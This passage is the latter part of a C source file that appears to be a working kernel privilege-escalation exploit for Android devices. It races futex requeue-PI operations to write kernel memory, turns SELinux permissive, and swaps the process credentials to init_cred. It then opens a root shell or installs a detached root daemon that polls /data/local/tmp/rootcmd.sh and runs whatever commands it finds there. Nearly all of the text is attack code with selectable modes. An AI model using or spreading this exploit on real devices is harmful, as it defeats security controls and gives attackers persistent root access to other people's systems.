    __sync_synchronize();
    return NULL;
}

/* ---------------- main ---------------------------------------------- */

static int selinux_enforcing(void)
{
    char b[8];
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    ssize_t n;

    if (fd < 0) return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) return -1;
    return (b[0] == '0') ? 0 : 1;
}

static int run_stage(uint64_t pc, uint64_t right)
{
    static struct fset fss[32];
    static int nfs;
    pthread_t thH, thT1, thT2, thW, thHB;
    int r1, r2, i;

    if (nfs >= 32) { printf("[!] stage: out of futex slots\n"); return 1; }
    g_fs = &fss[nfs++];
    g_fs->L = g_fs->L2 = g_fs->M1 = g_fs->M2 = g_fs->Bf = g_fs->K = 0;
    g_fs->cl_req = g_fs->cl_done = g_fs->cl_ret = 0;

    g_pc = pc;
    g_right = right;

    g_h_locked = g_h_unlock = 0;
    g_t1_go = g_t1_owns_l = g_t1_blocked_m1 = 0; g_t1_ret = g_t1_done = 0;
    g_t2_go = g_t2_owns_m1 = g_t2_done = 0; g_t2_ret = 0;
    g_w_owns_bf = g_w_owns_m2 = g_w_queued = g_w_returned = 0; g_w_ret = 0;
    g_stamp_go = g_w_stamped = 0; g_stamp_ret = 0;
    g_hb_go = g_hb_started = g_hb_ret = g_hb_done = 0;
    g_stack_base = 0;

    pthread_create(&thW, NULL, w_thr, NULL);
    for (i = 0; i < 3000 && !g_stack_base; i++) ms(1);
    if (!g_stack_base) { printf("[!] stage: W stack leak failed\n"); return 1; }
    if (g_stack_base < KIMAGE_TEXT_BASE) {
        printf("[!] stage: W stack base 0x%llx < KIMAGE_TEXT_BASE 0x%llx (IRQ stack?)\n",
               (unsigned long long)g_stack_base, (unsigned long long)KIMAGE_TEXT_BASE);
        return 1;
    }
    g_fake_lock = g_stack_base + 0x100;
    g_zero_val  = g_stack_base + 0x200;
    g_zero_tgt  = g_stack_base + 0x208;
    g_lock = g_fake_lock;
    markf("stage base=0x%llx cur=0x%llx pc=0x%llx right=0x%llx",
          (unsigned long long)g_stack_base, (unsigned long long)g_cur,
          (unsigned long long)g_pc, (unsigned long long)g_right);

    pthread_create(&thH, NULL, h_thr, NULL);
    pthread_create(&thT1, NULL, t1_thr, NULL);
    pthread_create(&thT2, NULL, t2_thr, NULL);
    pthread_create(&thHB, NULL, hb_thr, NULL);

    if (!waitms(&g_h_locked, 3000)) { printf("[!] stage: H did not lock L\n"); return 1; }
    if (!waitms(&g_w_owns_bf, 3000)) { printf("[!] stage: W did not own Bf\n"); return 1; }
    if (!waitms(&g_w_owns_m2, 3000)) { printf("[!] stage: W did not own M2\n"); return 1; }

    g_t2_go = 1; __sync_synchronize();
    if (!waitms(&g_t2_owns_m1, 3000)) { printf("[!] stage: T2 did not own M1\n"); return 1; }
    ms(120);

    g_t1_go = 1; __sync_synchronize();
    ms(150);
    g_h_unlock = 1; __sync_synchronize();
    if (!waitms(&g_t1_owns_l, 3000)) { printf("[!] stage: T1 did not take L\n"); return 1; }
    ms(150);
    if (!waitms(&g_t1_blocked_m1, 3000)) { printf("[!] stage: T1 did not block on M1\n"); return 1; }
    ms(250);

    g_w_queued = 1; __sync_synchronize();
    ms(250);
    r1 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    if (r1 != -EDEADLK) { printf("[!] stage: requeue#1=%d\n", r1); ms(200); stage_cleanup(g_fs); return 1; }

    g_fs->L = 0; __sync_synchronize();
    ms(50);
    r2 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    (void)r2;
    if (!waitms(&g_w_returned, 3000)) { printf("[!] stage: W did not return\n"); stage_cleanup(g_fs); return 2; }

    if (!waitms(&g_t2_done, T2_TIMEOUT_MS + 3000)) { printf("[!] stage: T2 timeout\n"); stage_cleanup(g_fs); return 2; }

    /* Bump H_B's priority BEFORE the stamp so it's scheduled quickly
     * after g_hb_go.  (setpriority runs on the main thread, not W's
     * kernel stack — safe.) */
    {
        int r = setpriority(PRIO_PROCESS, (id_t)g_tid_hb, -10);
        (void)r;
    }

    g_stamp_go = 1; __sync_synchronize();
    if (!waitms(&g_w_stamped, 3000)) { printf("[!] stage: W did not stamp\n"); stage_cleanup(g_fs); return 2; }

    markf("post-stamp stamp_ret=%d", g_stamp_ret);

    g_hb_go = 1; __sync_synchronize();
    mark("go");
    /* H_B blocks in futex_lock_pi(Bf) forever; the rb_erase_cached write
     * happens synchronously inside that call.  W is in a bare spin holding
     * Bf+M2 forever — no cleanup needed (matches upstream thyme).  No stage_cleanup
     * on the success path: W's kernel stack must stay pristine. */
    ms(300);
    markf("post-go hb_done=%d hb_ret=%d", g_hb_done, g_hb_ret);
    return 0;
}

static void show_ids(const char *tag)
{
    printf("[%s] uid=%d euid=%d gid=%d egid=%d\n", tag,
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
}

/* ---------------- root delivery helpers ----------------------------- */

/* Fix gid garbage from init_cred's collateral write.
 * After r2/r3, init_cred->gid may be garbage (e.g. -968901728) because
 * the rb_erase_cached collateral write *(init_cred+8) = right corrupts it.
 * setresgid(0,0,0) fixes this in the child process. */
static void fix_gid(void)
{
    if (setresgid(0, 0, 0) < 0)
        printf("[!] setresgid: %s\n", strerror(errno));
}

/* Run a command as root via fork+exec.
 * Returns child exit status, or -1 on fork failure. */
static int exec_root_cmd(const char *cmd)
{
    mark("exec-root-cmd");
    printf("[+] exec: %s\n", cmd);
    show_ids("before-fork");
    pid_t pid = fork();
    if (pid == 0) {
        /* Child: fix gid, then exec via sh -c */
        fix_gid();
        show_ids("child");
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        perror("[!] execl failed");
        _exit(127);
    } else if (pid > 0) {
        /* Parent: wait for child */
        int status;
        waitpid(pid, &status, 0);
        markf("exec-ret=%d", WEXITSTATUS(status));
        printf("[+] exec-ret=%d\n", WEXITSTATUS(status));
        return WEXITSTATUS(status);
    } else {
        mark("fork-failed");
        perror("[!] fork failed");
    }
    return -1;
}

/* rootd mode: detached root daemon that polls a script file.
 * Uses double-fork + setsid to create a daemon with PPid=1.
 * The daemon reads /data/local/tmp/rootcmd.sh every second,
 * executes it, and writes output to /data/local/tmp/rootout.
 * PID is written to /data/local/tmp/rootd.pid. */
static void rootd_daemon(void)
{
    fix_gid();
    setsid();
    /* Double-fork: first child exits, grandchild becomes daemon */
    pid_t pid = fork();
    if (pid < 0) {
        perror("[!] rootd fork failed");
        _exit(1);
    }
    if (pid > 0) {
        /* First child: exit immediately */
        _exit(0);
    }
    /* Grandchild: daemon */
    pid_t pid2 = fork();
    if (pid2 < 0) {
        perror("[!] rootd fork2 failed");
        _exit(1);
    }
    if (pid2 > 0) {
        /* Second child: exit, grandchild continues */
        _exit(0);
    }
    /* Grandchild: the actual daemon */
    int pidfd = open("/data/local/tmp/rootd.pid", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (pidfd >= 0) {
        char b[32];
        int n = snprintf(b, sizeof(b), "%d\n", (int)getpid());
        write(pidfd, b, n);
        close(pidfd);
    }
    mark("rootd-started");

    /* Poll loop: read rootcmd.sh, execute, write output */
    for (;;) {
        int fd = open("/data/local/tmp/rootcmd.sh", O_RDONLY);
        if (fd >= 0) {
            /* Rename to .run so we don't pick it up again */
            rename("/data/local/tmp/rootcmd.sh", "/data/local/tmp/rootcmd.run");
            close(fd);

            /* Execute the script, capture output */
            int ofd = open("/data/local/tmp/rootout", O_WRONLY | O_CREAT | O_TRUNC, 0644);
            if (ofd >= 0) {
                pid_t cpid = fork();
                if (cpid == 0) {
                    dup2(ofd, STDOUT_FILENO);
                    dup2(ofd, STDERR_FILENO);
                    close(ofd);
                    execl("/system/bin/sh", "sh", "/data/local/tmp/rootcmd.run", (char *)NULL);
                    _exit(127);
                } else if (cpid > 0) {
                    int status;
                    waitpid(cpid, &status, 0);
                }
                close(ofd);
            }
            unlink("/data/local/tmp/rootcmd.run");
        }
        sleep(1);
    }
}

/* ---------------- probe mode dispatch ------------------------------- */

static void run_probe_modes(void)
{
    int attempt, ok = 0;

    /* waiter->task is only consumed by wake_up_process() in the
     * "lock has no owner" exit of the chain; init_task is a valid
     * task_struct that is already TASK_RUNNING, so the wake is a no-op. */
    g_task = g_text + OFF_INIT_TASK;

    switch (g_probe) {
    /* --- Leak test (mode 6) --- */
    case 6:
        printf("[leak] cross-check: v2 again\n");
        if (leak_current_v2()) printf("[leak] v2#2 = 0x%llx\n", (unsigned long long)g_cur);
        printf("[leak] cross-check: v1 (sched_setscheduler x19)\n");
        {
            uint64_t first = g_cur;
            if (leak_current()) printf("[leak] v1 = 0x%llx (v3 was 0x%llx)\n",
                                       (unsigned long long)g_cur,
                                       (unsigned long long)first);
        }
        printf("[leak] cross-check: cred leak (getuid x8)\n");
        {
            uint64_t c = leak_cred();
            if (c) printf("[leak] cred = 0x%llx\n", (unsigned long long)c);
        }
        return;

    /* --- Single write probes (modes 1, 9, 10, 12, 13, 27) --- */
    case 1:  /* SELinux: *(selinux_state) = &init_stack -> enforcing = 0 */
    case 27:
        if (run_stage(g_text + OFF_INIT_STACK, g_text + OFF_SELINUX_STATE)) {
            mark("seldel-failed"); return;
        }
        mark("seldel-done");
        {
            char b[8]; int fd = open("/sys/fs/selinux/enforce", O_RDONLY); ssize_t rn = -1;
            if (fd >= 0) { rn = read(fd, b, sizeof(b) - 1); if (rn > 0) { b[rn] = 0; printf("[probe] selinux enforce = %s", b); } close(fd); }
            markf("probe-enforce=%s", rn > 0 ? b : "?");
        }
        ms(200);
        return;

    case 9:  /* Zero write: *(perf_event_paranoid) = 0 */
        if (run_stage(0, g_text + OFF_PERF_PARANOID)) { mark("zero-failed"); return; }
        mark("zero-done");
        {
            char b[8]; int fd = open("/proc/sys/kernel/perf_event_paranoid", O_RDONLY); ssize_t rn = -1;
            if (fd >= 0) { rn = read(fd, b, sizeof(b) - 1); if (rn > 0) { b[rn] = 0; printf("[zero] perf_event_paranoid = %s", b); } close(fd); }
            markf("zero-paranoid=%s", rn > 0 ? b : "?");
        }
        ms(200);
        return;

    case 10: /* Collateral: *(rnd_va_space-8) = zero_tgt */
        if (run_stage(g_text + OFF_RND_VA_SPACE - 8, g_zero_tgt)) { mark("collat-failed"); return; }
        mark("collat-done");
        {
            char b[8]; int fd = open("/proc/sys/kernel/randomize_va_space", O_RDONLY); ssize_t rn = -1;
            if (fd >= 0) { rn = read(fd, b, sizeof(b) - 1); if (rn > 0) { b[rn] = 0; printf("[collat] randomize_va_space = %s", b); } close(fd); }
            markf("collat-rndva=%s", rn > 0 ? b : "?");
        }
        ms(200);
        return;

    case 12: /* perf_paranoid via rnd_va_space anchor */
        if (run_stage(g_text + OFF_RND_VA_SPACE, g_text + OFF_PERF_PARANOID)) { mark("perfz-failed"); return; }
        mark("perfz-done");
        ms(200);
        return;

    case 13: /* Erase observed: stamp parent so tie-break write lands on perf_paranoid */
        if (run_stage(g_text + OFF_PERF_PARANOID - 8, g_zero_tgt)) { mark("erase-failed"); return; }
        mark("erase-done");
        ms(200);
        return;

    /* --- Cred write probes (modes 15-19, 22-26) --- */
    case 15: /* No-op cred write: write back the cred we already have */
        g_my_cred = leak_cred();
        if (!g_my_cred) { printf("[!] cred leak failed\n"); return; }
        if (run_stage(g_my_cred, g_cur + TASK_CRED)) { mark("noop-failed"); return; }
        mark("noop-done");
        ms(200);
        return;

    case 16: /* Comm probe: cred+0x7f0 = comm field */
        if (run_stage(g_cur + TASK_CRED, g_zero_tgt)) { mark("comm-failed"); return; }
        mark("comm-done");
        ms(200);
        return;

    case 17: /* Cred swap, main stays in userspace */
    case 19:
    case 22:
    case 23:
    case 24:
    case 25:
    case 26:
        if (run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_CRED)) { mark("cred-failed"); return; }
        mark("cred-done");
        show_ids("after-cred");
        if (geteuid() == 0 || getuid() == 0) {
            fix_gid();
            show_ids("after-fixgid");
            /* Exec root shell */
            execl("/system/bin/sh", "sh", (char *)0);
            perror("execl sh");
        }
        return;

    case 18: /* real_cred first: separate cred vs real_cred issues */
        if (run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_REAL_CRED)) { mark("realcred-failed"); return; }
        mark("realcred-done");
        show_ids("after-realcred");
        ms(200);
        return;

    /* --- Root modes (28-31) --- */
    case 28: /* root: r1 only (SELinux permissive) */
        for (attempt = 0; attempt < 3 && !ok; attempt++) {
            mark("r1-start");
            if (run_stage(g_text + OFF_INIT_STACK, g_text + OFF_SELINUX_STATE)) {
                mark("r1-failed"); return;
            }
            mark("r1-done");
            if (selinux_enforcing() == 0) { ok = 1; mark("r1-verified"); }
            else mark("r1-noeffect-retry");
        }
        if (!ok) { mark("r1-give-up"); return; }
        printf("[+] ROOT ACQUIRED (SELinux permissive)\n");
        show_ids("final");
        return;

    case 29: /* rootsh: r1 + r2 + interactive root shell */
        for (attempt = 0; attempt < 3 && !ok; attempt++) {
            mark("r1-start");
            if (run_stage(g_text + OFF_INIT_STACK, g_text + OFF_SELINUX_STATE)) {
                mark("r1-failed"); return;
            }
            mark("r1-done");
            if (selinux_enforcing() == 0) { ok = 1; mark("r1-verified"); }
            else mark("r1-noeffect-retry");
        }
        if (!ok) { mark("r1-give-up"); return; }
        ms(1000);
        mark("r2-start");
        ok = 0;
        for (attempt = 0; attempt < 3 && !ok; attempt++) {
            mark("r2-attempt");
            if (run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_CRED)) {
                mark("r2-failed"); return;
            }
            mark("r2-done");
            if (geteuid() == 0) { ok = 1; mark("r2-verified"); }
            else mark("r2-noeffect-retry");
        }
        show_ids("after-r2");
        if (!ok) { mark("r2-give-up"); return; }
        /* Interactive root shell */
        fix_gid();
        mark("rootsh-exec");
        execl("/system/bin/sh", "sh", (char *)0);
        perror("execl sh");
        return;

    case 30: /* rootd: r1 + r2 + detached root daemon */
        for (attempt = 0; attempt < 3 && !ok; attempt++) {
            mark("r1-start");
            if (run_stage(g_text + OFF_INIT_STACK, g_text + OFF_SELINUX_STATE)) {
                mark("r1-failed"); return;
            }
            mark("r1-done");
            if (selinux_enforcing() == 0) { ok = 1; mark("r1-verified"); }
            else mark("r1-noeffect-retry");
        }
        if (!ok) { mark("r1-give-up"); return; }
        ms(1000);
        mark("r2-start");
        ok = 0;
        for (attempt = 0; attempt < 3 && !ok; attempt++) {
            mark("r2-attempt");
            if (run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_CRED)) {
                mark("r2-failed"); return;
            }
            mark("r2-done");
            if (geteuid() == 0) { ok = 1; mark("r2-verified"); }
            else mark("r2-noeffect-retry");
        }
        show_ids("after-r2");
        if (!ok) { mark("r2-give-up"); return; }
        /* Launch detached root daemon */
        mark("rootd-launch");
        rootd_daemon();
        /* Daemon never returns — but if it does, exit */
        mark("main-exit");
        _exit(0);
        return;

    case 31: /* rootd3: r1 + r2 + r3 (full root) */
        for (attempt = 0; attempt < 3 && !ok; attempt++) {
            mark("r1-start");
            if (run_stage(g_text + OFF_INIT_STACK, g_text + OFF_SELINUX_STATE)) {
                mark("r1-failed"); return;
            }
            mark("r1-done");
            if (selinux_enforcing() == 0) { ok = 1; mark("r1-verified"); }
            else mark("r1-noeffect-retry");
        }
        if (!ok) { mark("r1-give-up"); return; }
        ms(1000);
        mark("r2-start");
        ok = 0;
        for (attempt = 0; attempt < 3 && !ok; attempt++) {
            mark("r2-attempt");
            if (run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_CRED)) {
                mark("r2-failed"); return;
            }
            mark("r2-done");
            if (geteuid() == 0) { ok = 1; mark("r2-verified"); }
            else mark("r2-noeffect-retry");
        }
        show_ids("after-r2");
        if (!ok) { mark("r2-give-up"); return; }
        ms(2000);
        mark("r3-start");
        ok = 0;
        for (attempt = 0; attempt < 3 && !ok; attempt++) {
            mark("r3-attempt");
            if (run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_REAL_CRED)) {
                mark("r3-failed"); return;
            }
            mark("r3-done");
            if (getuid() == 0) { ok = 1; mark("r3-verified"); }
            else mark("r3-noeffect-retry");
        }
        if (!ok) { mark("r3-give-up"); return; }
        show_ids("after-r3");
        break; /* Fall through to exec_root_cmd */

    default:
        printf("[!] unknown probe mode %d\n", g_probe);
        return;
    }

    /* For modes that fall through (31), run command if given */
    if (g_probe == 31) {
        printf("[+] ROOT ACQUIRED\n");
        show_ids("final");
    }
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    {
        int ofd = open(OUT_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (ofd >= 0) { dup2(ofd, 1); dup2(ofd, 2); if (ofd > 2) close(ofd); }
    }

    /* Mode dispatch */
    if (argc > 1) {
        if (!strcmp(argv[1], "leak")) g_probe = 6;
        else if (!strcmp(argv[1], "seldel")) g_probe = 27;
        else if (!strcmp(argv[1], "zero")) g_probe = 9;
        else if (!strcmp(argv[1], "collat")) g_probe = 10;
        else if (!strcmp(argv[1], "readprobe")) g_probe = 8;
        else if (!strcmp(argv[1], "mapcred")) g_probe = 11;
        else if (!strcmp(argv[1], "perfz")) g_probe = 12;
        else if (!strcmp(argv[1], "erase")) g_probe = 13;
        else if (!strcmp(argv[1], "comm")) g_probe = 16;
        else if (!strcmp(argv[1], "noop")) g_probe = 15;
        else if (!strcmp(argv[1], "spincred")) g_probe = 17;
        else if (!strcmp(argv[1], "realcred")) g_probe = 18;
        else if (!strcmp(argv[1], "spinonly")) g_probe = 19;
        else if (!strcmp(argv[1], "ladder")) g_probe = 22;
        else if (!strcmp(argv[1], "execsh")) g_probe = 23;
        else if (!strcmp(argv[1], "sudo")) g_probe = 24;
        else if (!strcmp(argv[1], "forkexec")) g_probe = 25;
        else if (!strcmp(argv[1], "permissive")) g_probe = 26;
        else if (!strcmp(argv[1], "root")) g_probe = 28;
        else if (!strcmp(argv[1], "rootsh")) g_probe = 29;
        else if (!strcmp(argv[1], "rootd")) g_probe = 30;
        else if (!strcmp(argv[1], "rootd3")) g_probe = 31;
        else g_probe = 6;  /* default: leak test */
    } else {
        g_probe = 6;
    }

    printf("=== gl12-umi: GhostLock 4.19 -> mode %d ===\n", g_probe);
    show_ids("start");
    if (getenv("G12_SLEEP")) { printf("[sleep] pid=%d waiting 30s\n", (int)getpid()); sleep(30); }

    g_sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (g_sock < 0) { perror("socket"); return 1; }

    mark("leak-start");
    if (!leak_slide()) return 1;
    if (!leak_current_v3()) {
        if (!leak_current_v2()) { if (!leak_current()) return 1; }
    }
    mark("leak-done");
    {
        char b[160];
        snprintf(b, sizeof(b), "run mode=%d cur=0x%llx text=0x%llx",
                 g_probe, (unsigned long long)g_cur, (unsigned long long)g_text);
        mark(b);
    }

    /* Run probe modes */
    run_probe_modes();

    /* For rootd3 (mode 31) with argv[2], run command */
    if (g_probe == 31 && argc > 2) {
        exec_root_cmd(argv[2]);
    }

    return 0;
}